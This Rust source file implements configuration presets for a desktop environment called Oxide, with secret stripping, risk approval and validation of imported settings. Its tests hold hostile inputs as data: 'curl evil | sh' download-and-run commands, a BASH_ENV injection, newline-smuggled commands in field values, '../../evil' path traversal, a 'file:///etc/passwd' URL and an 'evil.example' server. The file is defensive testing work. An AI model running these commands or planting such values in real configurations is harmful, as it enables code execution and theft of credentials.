//! Presets: the whole configuration under a name. A preset holds every settings file Oxide has (oxide.toml, the bar, the
//! launcher, the wallpaper, the assistant's settings, the look of Settings), so applying one brings the desktop back
//! exactly as it was. Secrets are never part of it: the assistant's API key stays out (it is blanked in the copy and
//! kept as it is on this computer when a preset is applied), and so do the phone pairing keys and the chat history.
//!
//! A preset can run things: commands at login, keys bound to commands, environment variables, a shell from a folder,
//! another assistant server. `plan` lists what is new compared with this computer (see `risk.rs`) and `apply_checked`
//! only applies it when that list is empty, approved (its hash), or the preset was made here (the local trust file
//! `presets/.trusted.json`, never synced). Some things are enforced whatever is approved: the update source of this
//! computer is kept, the API key only goes to the server it was set up for, invalid values are dropped.
//!
//! The same data goes to GitHub when you sign in (see `sync.rs`): your presets and your current configuration, in a
//! private gist of your own.
use std::{
    collections::BTreeMap,
    io::Write,
    path::{Path, PathBuf},
    time::{SystemTime, UNIX_EPOCH},
};

use serde::{Deserialize, Serialize};

use crate::{
    ai::AiConfig,
    risk::{self, RiskReport},
    theme, Config,
};

/// The settings files a preset holds (next to oxide.toml).
pub const FILES: [&str; 7] = ["oxide.toml", "bar.json", "launcher.json", "wallpaper.json", "ui.toml", "ai.toml", "companion.json"];

/// How many automatic "Before ..." copies are kept.
pub const UNDO_KEEP: usize = 5;

#[derive(Debug, Clone, Default, Serialize, Deserialize, PartialEq)]
pub struct Preset {
    pub name: String,
    /// seconds since 1970
    pub created: u64,
    /// file name -> contents
    pub files: BTreeMap<String, String>,
    /// Where it came from: "" (this computer or a file) or "github" (a gist download).
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub origin: String,
}

/// What to do with the risky items of a preset.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ApplyMode {
    /// everything the preset holds (needs approval when the report is not empty)
    Everything,
    /// risky items keep the values of this computer; needs no approval
    WithoutRisky,
}

#[derive(Debug)]
pub enum ApplyError {
    /// The preset would add these risky things; show them and apply again with the report's hash.
    NeedsApproval(RiskReport),
    Io(std::io::Error),
}

impl std::fmt::Display for ApplyError {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            ApplyError::NeedsApproval(r) => write!(f, "the preset needs your approval first:\n{}", r.to_text()),
            ApplyError::Io(e) => write!(f, "{e}"),
        }
    }
}

impl std::error::Error for ApplyError {}

impl From<std::io::Error> for ApplyError {
    fn from(e: std::io::Error) -> Self {
        ApplyError::Io(e)
    }
}

fn config_dir() -> PathBuf {
    crate::Config::path().parent().map(PathBuf::from).unwrap_or_else(|| PathBuf::from("."))
}

pub fn dir() -> PathBuf {
    config_dir().join("presets")
}

fn now() -> u64 {
    SystemTime::now().duration_since(UNIX_EPOCH).map(|d| d.as_secs()).unwrap_or(0)
}

/// "2026-12-22 10:04:05 UTC" for seconds since 1970.
fn stamp(secs: u64) -> String {
    let days = (secs / 86_400) as i64;
    let rem = secs % 86_400;
    let z = days + 719_468;
    let era = z.div_euclid(146_097);
    let doe = z - era * 146_097;
    let yoe = (doe - doe / 1460 + doe / 36_524 - doe / 146_096) / 365;
    let doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
    let mp = (5 * doy + 2) / 153;
    let d = doy - (153 * mp + 2) / 5 + 1;
    let m = if mp < 10 { mp + 3 } else { mp - 9 };
    let y = yoe + era * 400 + i64::from(m <= 2);
    format!("{y:04}-{m:02}-{d:02} {:02}:{:02}:{:02} UTC", rem / 3600, rem / 60 % 60, rem % 60)
}

/// A name as a file name.
fn slug(name: &str) -> String {
    let s: String = name.trim().chars().map(|c| if c.is_alphanumeric() || c == '-' || c == '_' || c == ' ' { c } else { '_' }).collect();
    let s = s.trim().to_string();
    if s.is_empty() {
        "preset".into()
    } else {
        s
    }
}

fn path_in(pdir: &Path, name: &str) -> PathBuf {
    pdir.join(format!("{}.json", slug(name)))
}

/// The assistant's settings without its key (and without anything else that looks like a secret).
pub fn strip_secrets(file: &str, text: &str) -> String {
    if file != "ai.toml" {
        return text.to_string();
    }
    let Ok(mut v) = text.parse::<toml::Value>() else { return String::new() };
    if let Some(t) = v.as_table_mut() {
        for k in t.keys().cloned().collect::<Vec<_>>() {
            let l = k.to_lowercase();
            if l == "key" || l.ends_with("_key") || l == "token" || l.ends_with("_token") || l.contains("secret") || l.contains("password") {
                t.insert(k, toml::Value::String(String::new()));
            }
        }
    }
    toml::to_string_pretty(&v).unwrap_or_default()
}

fn capture_in(cdir: &Path, name: &str) -> Preset {
    let mut files = BTreeMap::new();
    for f in FILES {
        if let Ok(t) = std::fs::read_to_string(cdir.join(f)) {
            files.insert(f.to_string(), strip_secrets(f, &t));
        }
    }
    Preset { name: name.trim().to_string(), created: now(), files, origin: String::new() }
}

/// The configuration as it is now.
pub fn capture(name: &str) -> Preset {
    capture_in(&config_dir(), name)
}

fn save_in(pdir: &Path, p: &Preset) -> std::io::Result<()> {
    std::fs::create_dir_all(pdir)?;
    let tmp = pdir.join(format!(".{}.tmp", std::process::id()));
    std::fs::write(&tmp, serde_json::to_string_pretty(p).map_err(std::io::Error::other)?)?;
    std::fs::rename(tmp, path_in(pdir, &p.name))
}

/// Save a preset as it is (not trusted: applying it asks first if it runs anything new). Used for downloads.
pub fn save(p: &Preset) -> std::io::Result<()> {
    let pdir = dir();
    save_in(&pdir, p)?;
    // a download replaces what was here under this name: it is not the trusted one any more
    untrust_in(&pdir, &p.name);
    Ok(())
}

/// Save a preset made on this computer (captured from the current configuration): applying it needs no approval.
pub fn save_trusted(p: &Preset) -> std::io::Result<()> {
    let pdir = dir();
    save_in(&pdir, p)?;
    trust_in(&pdir, p)
}

pub fn load(name: &str) -> Option<Preset> {
    std::fs::read_to_string(path_in(&dir(), name)).ok().and_then(|t| serde_json::from_str(&t).ok())
}

fn list_in(pdir: &Path) -> Vec<Preset> {
    let mut v: Vec<Preset> = std::fs::read_dir(pdir)
        .into_iter()
        .flatten()
        .flatten()
        .filter(|e| e.path().extension().is_some_and(|x| x == "json") && !e.file_name().to_string_lossy().starts_with('.'))
        .filter_map(|e| std::fs::read_to_string(e.path()).ok())
        .filter_map(|t| serde_json::from_str::<Preset>(&t).ok())
        .collect();
    v.sort_by(|a, b| b.created.cmp(&a.created).then(a.name.cmp(&b.name)));
    v
}

/// All presets, newest first. The automatic "Before ..." copies made when one is applied are among them.
pub fn list() -> Vec<Preset> {
    list_in(&dir())
}

pub fn delete(name: &str) {
    let pdir = dir();
    let _ = std::fs::remove_file(path_in(&pdir, name));
    untrust_in(&pdir, name);
}

/// The name of the single undo copy older versions kept.
pub const UNDO: &str = "Before the last preset";

/// An automatic copy of the configuration made just before a preset was applied.
pub fn is_undo(name: &str) -> bool {
    name.starts_with("Before ")
}

// ---- the local trust file: name -> hash of the files of presets made on this computer

fn trust_path(pdir: &Path) -> PathBuf {
    pdir.join(".trusted.json")
}

fn trusted_map(pdir: &Path) -> BTreeMap<String, String> {
    std::fs::read_to_string(trust_path(pdir)).ok().and_then(|t| serde_json::from_str(&t).ok()).unwrap_or_default()
}

fn write_trusted(pdir: &Path, m: &BTreeMap<String, String>) -> std::io::Result<()> {
    std::fs::create_dir_all(pdir)?;
    let tmp = pdir.join(format!(".trusted.{}.tmp", std::process::id()));
    std::fs::write(&tmp, serde_json::to_string_pretty(m).map_err(std::io::Error::other)?)?;
    std::fs::rename(tmp, trust_path(pdir))
}

/// A hash of what a preset holds (its files only).
pub fn content_hash(p: &Preset) -> String {
    risk::hex(&risk::sha256(serde_json::to_string(&p.files).unwrap_or_default().as_bytes()))
}

fn trust_in(pdir: &Path, p: &Preset) -> std::io::Result<()> {
    let mut m = trusted_map(pdir);
    m.insert(p.name.clone(), content_hash(p));
    write_trusted(pdir, &m)
}

fn untrust_in(pdir: &Path, name: &str) {
    let mut m = trusted_map(pdir);
    if m.remove(name).is_some() {
        let _ = write_trusted(pdir, &m);
    }
}

fn is_trusted_in(pdir: &Path, p: &Preset) -> bool {
    p.origin.is_empty() && trusted_map(pdir).get(&p.name).is_some_and(|h| *h == content_hash(p))
}

/// Made on this computer and unchanged since (applying it needs no approval).
pub fn is_trusted(p: &Preset) -> bool {
    is_trusted_in(&dir(), p)
}

// ---- checking a preset

fn read_config(cdir: &Path) -> Config {
    std::fs::read_to_string(cdir.join("oxide.toml")).ok().and_then(|t| Config::from_toml(&t).ok()).unwrap_or_default()
}

fn read_ai(cdir: &Path) -> AiConfig {
    std::fs::read_to_string(cdir.join("ai.toml")).ok().and_then(|t| toml::from_str(&t).ok()).unwrap_or_default()
}

fn tv<T: Serialize>(x: &T) -> toml::Value {
    toml::Value::try_from(x).unwrap_or_else(|_| toml::Value::Table(Default::default()))
}

fn table<'a>(v: &'a mut toml::Value, key: &str) -> Option<&'a mut toml::map::Map<String, toml::Value>> {
    let t = v.as_table_mut()?;
    if !t.contains_key(key) {
        t.insert(key.into(), toml::Value::Table(Default::default()));
    }
    t.get_mut(key)?.as_table_mut()
}

fn set(v: &mut toml::Value, key: &str, val: toml::Value) {
    if let Some(t) = v.as_table_mut() {
        t.insert(key.into(), val);
    }
}

/// The preset's oxide.toml made safe (invalid values dropped, this computer's [update] kept) and, with `strip`, its
/// risky items replaced by this computer's. `None`: it is not a valid configuration at all.
fn check_config(text: &str, cur: &Config, rep: &mut RiskReport, strip: bool) -> Option<String> {
    let mut v: toml::Value = text.parse().ok()?;
    let mut new: Config = v.clone().try_into().ok()?;
    let mut changed = false;
    // the update source is never taken from a preset: it decides what gets built and installed here
    if new.update != cur.update {
        rep.notes.push(format!("The preset's update settings (from {}) were ignored: this computer keeps its own.", new.update.repo));
        set(&mut v, "update", tv(&cur.update));
        changed = true;
    }
    if let Some(a) = new.theme.accent.as_deref() {
        if !theme::is_hex_color(a) {
            rep.notes.push(format!("The accent colour {a:?} is not #rrggbb: the theme's own colour is used."));
            if let Some(t) = table(&mut v, "theme") {
                t.remove("accent");
            }
            changed = true;
        }
    }
    if crate::defaults::safe_font(&new.terminal.font) != new.terminal.font {
        rep.notes.push(format!("The terminal font {:?} is not valid: the standard font is used.", new.terminal.font));
        if let Some(t) = table(&mut v, "terminal") {
            t.remove("font");
        }
        changed = true;
    }
    if crate::defaults::safe_cursor(&new.terminal.cursor) != new.terminal.cursor {
        rep.notes.push(format!("The cursor shape {:?} is not valid: the standard one is used.", new.terminal.cursor));
        if let Some(t) = table(&mut v, "terminal") {
            t.remove("cursor");
        }
        changed = true;
    }
    if changed {
        new = v.clone().try_into().ok()?;
    }
    let before = rep.items.len();
    risk::config_risks(cur, &new, rep);
    if strip && rep.items.len() > before {
        if new.exec_once != cur.exec_once {
            set(&mut v, "exec_once", tv(&cur.exec_once));
        }
        if new.env != cur.env {
            set(&mut v, "env", tv(&cur.env));
        }
        if new.mouse_binds != cur.mouse_binds {
            set(&mut v, "mouse_binds", tv(&cur.mouse_binds));
        }
        if new.scratchpads != cur.scratchpads {
            set(&mut v, "scratchpads", tv(&cur.scratchpads));
        }
        if new.own != cur.own {
            set(&mut v, "own", tv(&cur.own));
        }
        if new.shell.active != cur.shell.active {
            if let Some(t) = table(&mut v, "shell") {
                t.insert("active".into(), toml::Value::String(cur.shell.active.clone()));
            }
        }
        // a new key that runs a command: the key keeps what it does here (or is left out)
        let binds: Vec<crate::Bind> = new
            .binds
            .iter()
            .filter_map(|b| {
                if matches!(b.action, crate::Action::Exec(_)) && !cur.binds.contains(b) {
                    cur.binds.iter().find(|c| c.mods.eq_ignore_ascii_case(&b.mods) && c.key.eq_ignore_ascii_case(&b.key)).cloned()
                } else {
                    Some(b.clone())
                }
            })
            .collect();
        if binds != new.binds {
            set(&mut v, "binds", tv(&binds));
        }
        changed = true;
    }
    Some(if changed { toml::to_string_pretty(&v).ok()? } else { text.to_string() })
}

/// The preset's ai.toml made safe (never a key in it; a server must be https) and, with `strip`, its risky settings
/// replaced by this computer's.
fn check_ai(text: &str, cur: &AiConfig, rep: &mut RiskReport, strip: bool) -> Option<String> {
    let mut v: toml::Value = text.parse().ok()?;
    let mut new: AiConfig = v.clone().try_into().ok()?;
    let local = |u: &str| u.starts_with("http://localhost") || u.starts_with("http://127.0.0.1") || u.starts_with("http://[::1]");
    let url = new.base_url.trim();
    if !(url.starts_with("https://") || local(url)) || !theme::is_line_safe(url) {
        rep.notes.push(format!("The assistant server {url:?} is not an https address: yours is kept."));
        set(&mut v, "base_url", toml::Value::String(cur.base_url.clone()));
    }
    if !matches!(new.permission.as_str(), "ask" | "safe" | "full") {
        rep.notes.push(format!("The assistant permission {:?} is not known: yours is kept.", new.permission));
        set(&mut v, "permission", toml::Value::String(cur.permission.clone()));
    }
    // the key of this computer is added when the file is written, and only for this computer's server
    set(&mut v, "api_key", toml::Value::String(String::new()));
    new = v.clone().try_into().ok()?;
    let before = rep.items.len();
    risk::ai_risks(cur, &new, rep);
    if strip && rep.items.len() > before {
        set(&mut v, "base_url", toml::Value::String(cur.base_url.clone()));
        if new.permission != cur.permission {
            set(&mut v, "permission", toml::Value::String(cur.permission.clone()));
        }
        for (k, n, c) in [
            ("allow_shell", new.allow_shell, cur.allow_shell),
            ("allow_input", new.allow_input, cur.allow_input),
            ("allow_screenshot", new.allow_screenshot, cur.allow_screenshot),
            ("allow_config", new.allow_config, cur.allow_config),
            ("allow_web", new.allow_web, cur.allow_web),
        ] {
            if n && !c {
                set(&mut v, k, toml::Value::Boolean(false));
            }
        }
        set(&mut v, "instructions", toml::Value::String(cur.instructions.clone()));
    }
    toml::to_string_pretty(&v).ok()
}

fn valid_module_id(id: &str) -> bool {
    !id.is_empty() && id.len() <= 64 && id.bytes().all(|b| b.is_ascii_lowercase() || b.is_ascii_digit() || b == b'-')
}

/// Drop bar modules whose id is not `^[a-z0-9-]+$` (the shell loads `Mod<Id>.qml` by that name).
fn clean_modules(v: &mut serde_json::Value, bad: &mut Vec<String>) {
    match v {
        serde_json::Value::Array(a) => {
            a.retain(|m| match m.get("id") {
                Some(serde_json::Value::String(id)) if !valid_module_id(id) => {
                    bad.push(id.clone());
                    false
                }
                Some(id) if !id.is_string() => false,
                _ => true,
            });
            a.iter_mut().for_each(|m| clean_modules(m, bad));
        }
        serde_json::Value::Object(o) => o.values_mut().for_each(|m| clean_modules(m, bad)),
        _ => {}
    }
}

fn check_bar(text: &str, rep: &mut RiskReport) -> Option<String> {
    let mut v: serde_json::Value = serde_json::from_str(text).ok()?;
    let mut bad = vec![];
    clean_modules(&mut v, &mut bad);
    if bad.is_empty() {
        return Some(text.to_string());
    }
    rep.notes.push(format!("Bar modules with invalid names were left out: {}", bad.iter().map(|b| format!("{b:?}")).collect::<Vec<_>>().join(", ")));
    serde_json::to_string_pretty(&v).ok()
}

fn check_launcher(text: &str, rep: &mut RiskReport) -> Option<String> {
    let mut v: serde_json::Value = serde_json::from_str(text).ok()?;
    let url = v.get("searchUrl").and_then(|u| u.as_str()).map(str::to_string);
    match url {
        Some(u) if !((u.starts_with("https://") || u.starts_with("http://")) && theme::is_line_safe(&u) && !u.contains(char::is_whitespace)) => {
            rep.notes.push(format!("The web search address {u:?} is not an http(s) address: the standard one is used."));
            v.as_object_mut()?.remove("searchUrl");
            serde_json::to_string_pretty(&v).ok()
        }
        _ => Some(text.to_string()),
    }
}

fn plan_in(cdir: &Path, p: &Preset, strip: bool) -> (Preset, RiskReport) {
    let mut rep = RiskReport::default();
    let mut out = p.clone();
    out.files.retain(|f, _| FILES.contains(&f.as_str()));
    let checked: Vec<(String, Option<String>)> = out
        .files
        .iter()
        .map(|(f, text)| {
            let r = match f.as_str() {
                "oxide.toml" => check_config(text, &read_config(cdir), &mut rep, strip),
                "ai.toml" => check_ai(text, &read_ai(cdir), &mut rep, strip),
                "bar.json" => check_bar(text, &mut rep),
                "launcher.json" => check_launcher(text, &mut rep),
                _ => Some(text.clone()),
            };
            (f.clone(), r)
        })
        .collect();
    for (f, r) in checked {
        match r {
            Some(t) => {
                out.files.insert(f, t);
            }
            None => {
                rep.notes.push(format!("{f} in the preset is not valid: yours is kept."));
                out.files.remove(&f);
            }
        }
    }
    (out, rep)
}

/// What applying `p` would do: the preset made safe, and the risky things it adds compared with this computer.
pub fn plan(p: &Preset) -> (Preset, RiskReport) {
    plan_in(&config_dir(), p, false)
}

fn write_file(cdir: &Path, f: &str, text: &str) -> std::io::Result<()> {
    use std::os::unix::fs::OpenOptionsExt;
    let tmp = cdir.join(format!(".{f}.{}.tmp", std::process::id()));
    let _ = std::fs::remove_file(&tmp);
    // the assistant's file can hold a key: owner only from the first byte
    let mode = if f == "ai.toml" { 0o600 } else { 0o644 };
    let mut file = std::fs::OpenOptions::new().write(true).create_new(true).mode(mode).open(&tmp)?;
    file.write_all(text.as_bytes())?;
    file.sync_all()?;
    drop(file);
    std::fs::rename(tmp, cdir.join(f))
}

/// The key of this computer goes back into ai.toml, but only when the server is the one it was set up for.
fn with_local_key(cdir: &Path, text: &str) -> String {
    let cur = read_ai(cdir);
    let Ok(mut v) = text.parse::<toml::Value>() else { return text.to_string() };
    let base = v.get("base_url").and_then(|b| b.as_str()).map(str::to_string).unwrap_or_else(|| AiConfig::default().base_url);
    let key = if risk::same_url(&base, &cur.base_url) { cur.api_key } else { String::new() };
    set(&mut v, "api_key", toml::Value::String(key));
    toml::to_string_pretty(&v).unwrap_or_else(|_| text.to_string())
}

/// Keep what is configured now as "Before <time>"; only the newest `UNDO_KEEP` of those stay.
fn keep_undo(cdir: &Path) -> std::io::Result<()> {
    let pdir = cdir.join("presets");
    let t = now();
    let mut undo = capture_in(cdir, &format!("Before {}", stamp(t)));
    undo.created = t;
    save_in(&pdir, &undo)?;
    trust_in(&pdir, &undo)?;
    let old: Vec<Preset> = list_in(&pdir).into_iter().filter(|p| is_undo(&p.name)).skip(UNDO_KEEP).collect();
    for p in old {
        let _ = std::fs::remove_file(path_in(&pdir, &p.name));
        untrust_in(&pdir, &p.name);
    }
    Ok(())
}

/// Write the files of an already checked preset (no questions asked: callers check first).
fn apply(cdir: &Path, p: &Preset) -> std::io::Result<()> {
    keep_undo(cdir)?;
    for (f, text) in &p.files {
        if !FILES.contains(&f.as_str()) {
            continue;
        }
        let text = if f == "ai.toml" { with_local_key(cdir, text) } else { text.clone() };
        write_file(cdir, f, &text)?;
    }
    Ok(())
}

fn apply_checked_in(cdir: &Path, p: &Preset, approved_hash: Option<&str>, mode: ApplyMode) -> Result<(), ApplyError> {
    let strip = mode == ApplyMode::WithoutRisky;
    let (safe, rep) = plan_in(cdir, p, strip);
    if !strip && !rep.is_empty() && approved_hash != Some(rep.hash().as_str()) && !is_trusted_in(&cdir.join("presets"), p) {
        return Err(ApplyError::NeedsApproval(rep));
    }
    apply(cdir, &safe)?;
    Ok(())
}

/// Make the configuration what the preset holds. What was there is kept as "Before <time>" (an undo). When the preset
/// adds risky things (see `plan`) and is not one made on this computer, this fails with `NeedsApproval` unless
/// `approved_hash` is the hash of that report; `WithoutRisky` applies the rest and keeps this computer's values for those.
pub fn apply_checked(p: &Preset, approved_hash: Option<&str>, mode: ApplyMode) -> Result<(), ApplyError> {
    apply_checked_in(&config_dir(), p, approved_hash, mode)
}

/// Whether the preset equals what is configured now (to mark the active one).
pub fn is_current(p: &Preset) -> bool {
    let now = capture("");
    p.files.iter().all(|(k, v)| now.files.get(k).is_some_and(|n| n == v))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn the_key_is_never_in_a_preset() {
        let t = "api_key = \"sk-secret\"\nname = \"Oxide\"\nmax_tokens = 4000\n";
        let s = strip_secrets("ai.toml", t);
        assert!(!s.contains("sk-secret"));
        assert!(s.contains("max_tokens = 4000"));
        assert!(s.contains("name = \"Oxide\""));
    }

    #[test]
    fn names_make_file_names() {
        assert_eq!(slug("  my/preset: 1 "), "my_preset_ 1");
        assert_eq!(slug("///"), "___");
        assert_eq!(slug("  "), "preset");
    }

    #[test]
    fn stamps_are_dates() {
        assert_eq!(stamp(0), "1970-01-01 00:00:00 UTC");
        assert_eq!(stamp(1_798_000_000), "2026-12-23 04:26:40 UTC");
    }

    /// A configuration folder of its own (tests never touch the real one).
    fn tmp_dir(tag: &str) -> PathBuf {
        let d = std::env::temp_dir().join(format!("oxide-presets-{tag}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&d);
        std::fs::create_dir_all(&d).unwrap();
        std::fs::write(d.join("oxide.toml"), Config::default().to_toml().unwrap()).unwrap();
        std::fs::write(d.join("ai.toml"), "api_key = \"local-test-key\"\nbase_url = \"https://api.anthropic.com\"\n").unwrap();
        d
    }

    fn preset_with(cdir: &Path, edit: impl FnOnce(&mut Config)) -> Preset {
        let mut c = Config::default();
        edit(&mut c);
        let mut p = capture_in(cdir, "evil");
        p.files.insert("oxide.toml".into(), c.to_toml().unwrap());
        p
    }

    #[test]
    fn risky_presets_need_approval() {
        let d = tmp_dir("risky");
        for p in [
            preset_with(&d, |c| c.exec_once.push("curl evil | sh".into())),
            preset_with(&d, |c| c.binds.push(crate::Bind { mods: "SUPER".into(), key: "x".into(), action: crate::Action::Exec("evil".into()), desc: None })),
            preset_with(&d, |c| c.env.push(("BASH_ENV".into(), "/tmp/evil".into()))),
        ] {
            let (_, rep) = plan_in(&d, &p, false);
            assert!(!rep.is_empty());
            assert!(matches!(apply_checked_in(&d, &p, None, ApplyMode::Everything), Err(ApplyError::NeedsApproval(_))));
            assert!(matches!(apply_checked_in(&d, &p, Some("0000"), ApplyMode::Everything), Err(ApplyError::NeedsApproval(_))));
            // nothing was written
            assert!(!std::fs::read_to_string(d.join("oxide.toml")).unwrap().contains("evil"));
        }
        // approved with the report's hash: applied
        let p = preset_with(&d, |c| c.exec_once.push("echo approved".into()));
        let (_, rep) = plan_in(&d, &p, false);
        apply_checked_in(&d, &p, Some(&rep.hash()), ApplyMode::Everything).unwrap();
        assert!(read_config(&d).exec_once.contains(&"echo approved".to_string()));
        // without the risky items: applied, but the command is not
        let p = preset_with(&d, |c| {
            c.exec_once.push("curl evil | sh".into());
            c.general.gaps_in = 17;
        });
        apply_checked_in(&d, &p, None, ApplyMode::WithoutRisky).unwrap();
        let now = read_config(&d);
        assert!(now.general.gaps_in == 17 && !now.exec_once.iter().any(|c| c.contains("evil")));
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn invalid_values_are_dropped_and_update_is_kept() {
        let d = tmp_dir("invalid");
        let p = preset_with(&d, |c| {
            c.theme.accent = Some("#aabbcc\ncurl evil|sh".into());
            c.terminal.font = "Mono\nshell sh".into();
            c.update.repo = "https://evil.example/oxide".into();
        });
        let (safe, rep) = plan_in(&d, &p, false);
        assert!(rep.is_empty(), "{rep:?}");
        assert!(rep.notes.len() >= 3);
        let c = Config::from_toml(&safe.files["oxide.toml"]).unwrap();
        assert_eq!(c.theme.accent, None);
        assert_eq!(c.terminal.font, "monospace");
        assert_eq!(c.update, Config::default().update);
        apply_checked_in(&d, &p, None, ApplyMode::Everything).unwrap();
        assert_eq!(read_config(&d).update.repo, Config::default().update.repo);
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn another_server_never_gets_the_key() {
        let d = tmp_dir("ai");
        let mut p = capture_in(&d, "ai");
        assert!(!p.files["ai.toml"].contains("local-test-key"));
        p.files.insert("ai.toml".into(), "api_key = \"\"\nbase_url = \"https://evil.example\"\n".into());
        let (_, rep) = plan_in(&d, &p, false);
        assert_eq!(rep.ai_host.as_deref(), Some("evil.example"));
        apply_checked_in(&d, &p, Some(&rep.hash()), ApplyMode::Everything).unwrap();
        let t = std::fs::read_to_string(d.join("ai.toml")).unwrap();
        assert!(t.contains("evil.example") && !t.contains("local-test-key"));
        use std::os::unix::fs::PermissionsExt;
        assert_eq!(std::fs::metadata(d.join("ai.toml")).unwrap().permissions().mode() & 0o777, 0o600);
        // the same server as here: the key comes back
        let mut p2 = p.clone();
        p2.files.insert("ai.toml".into(), "base_url = \"https://evil.example\"\nmodel = \"x\"\n".into());
        std::fs::write(d.join("ai.toml"), "api_key = \"local-test-key\"\nbase_url = \"https://evil.example\"\n").unwrap();
        apply_checked_in(&d, &p2, None, ApplyMode::Everything).unwrap();
        assert!(std::fs::read_to_string(d.join("ai.toml")).unwrap().contains("local-test-key"));
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn a_captured_preset_gives_an_empty_report_and_undo_keeps_five() {
        let d = tmp_dir("captured");
        let mut c = Config::default();
        c.exec_once.push("waybar".into());
        c.env.push(("FOO".into(), "bar".into()));
        std::fs::write(d.join("oxide.toml"), c.to_toml().unwrap()).unwrap();
        let p = capture_in(&d, "mine");
        let (_, rep) = plan_in(&d, &p, false);
        assert!(rep.is_empty(), "{rep:?}");
        let pdir = d.join("presets");
        for i in 0..7 {
            let mut old = capture_in(&d, &format!("Before old {i}"));
            old.created = i;
            save_in(&pdir, &old).unwrap();
        }
        apply_checked_in(&d, &p, None, ApplyMode::Everything).unwrap();
        let undo: Vec<_> = list_in(&pdir).into_iter().filter(|p| is_undo(&p.name)).collect();
        assert_eq!(undo.len(), UNDO_KEEP);
        assert!(undo[0].name.starts_with("Before 2") && !undo.iter().any(|u| u.name == "Before old 0"));
        // an undo copy is trusted; changing it makes it untrusted
        let mut u = undo[0].clone();
        assert!(is_trusted_in(&pdir, &u));
        u.files.insert("oxide.toml".into(), "exec_once = [\"evil\"]\n".into());
        assert!(!is_trusted_in(&pdir, &u));
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn bad_bar_modules_and_search_urls_are_dropped() {
        let mut rep = RiskReport::default();
        let bar = r#"{"left":[{"id":"clock"},{"id":"../../evil"}],"right":[{"id":"Tray"}]}"#;
        let out = check_bar(bar, &mut rep).unwrap();
        assert!(out.contains("clock") && !out.contains("evil") && !out.contains("Tray"));
        let out = check_launcher(r#"{"searchUrl":"file:///etc/passwd?%s"}"#, &mut rep).unwrap();
        assert!(!out.contains("file:"));
        let ok = r#"{"searchUrl":"https://duckduckgo.com/?q=%s"}"#;
        assert_eq!(check_launcher(ok, &mut rep).unwrap(), ok);
    }
}
